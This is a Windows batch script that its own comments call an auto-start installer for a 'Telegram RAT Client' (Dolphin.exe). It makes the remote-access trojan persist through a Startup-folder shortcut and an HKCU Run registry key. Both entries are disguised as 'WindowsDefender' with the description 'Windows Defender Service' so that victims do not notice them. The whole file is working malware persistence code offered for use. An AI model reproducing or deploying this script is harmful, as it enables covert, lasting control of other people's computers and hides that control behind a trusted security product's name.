@echo off
REM Telegram RAT Client - Auto-start installer
REM Adds the compiled client to Windows startup

echo ========================================
echo   Telegram RAT - Auto-start Installer
echo ========================================
echo.

set "CURRENT_DIR=%~dp0"
set "EXE_PATH=%CURRENT_DIR%dist\Dolphin.exe"

if not exist "%EXE_PATH%" (
    echo [ERROR] Dolphin.exe not found at: %EXE_PATH%
    echo.
    echo Build it first:
    echo   build\build_client.bat
    pause
    exit /b 1
)

echo [1/3] Creating startup shortcut...
set "STARTUP_FOLDER=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
set "SHORTCUT_PATH=%STARTUP_FOLDER%\WindowsDefender.lnk"

powershell -Command "$WshShell = New-Object -ComObject WScript.Shell; $Shortcut = $WshShell.CreateShortcut('%SHORTCUT_PATH%'); $Shortcut.TargetPath = '%EXE_PATH%'; $Shortcut.WorkingDirectory = '%CURRENT_DIR%dist'; $Shortcut.Description = 'Windows Defender Service'; $Shortcut.Save()"

if exist "%SHORTCUT_PATH%" (
    echo [OK] Startup shortcut created
) else (
    echo [ERROR] Failed to create shortcut
    pause
    exit /b 1
)

echo.
echo [2/3] Adding to Registry...
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDefender" /t REG_SZ /d "\"%EXE_PATH%\"" /f >nul 2>&1

if %errorlevel% equ 0 (
    echo [OK] Registry entry added
) else (
    echo [WARNING] Registry entry failed (may need admin rights)
)

echo.
echo [3/3] Testing...
start "" "%EXE_PATH%"
timeout /t 5 /nobreak >nul
taskkill /F /IM Dolphin.exe >nul 2>&1

echo [OK] Test complete
echo.
echo ========================================
echo   Installation Complete!
echo ========================================
echo.
echo Dolphin.exe will start automatically on next Windows login.
echo To uninstall, run: uninstall_autostart.bat
echo.
pause
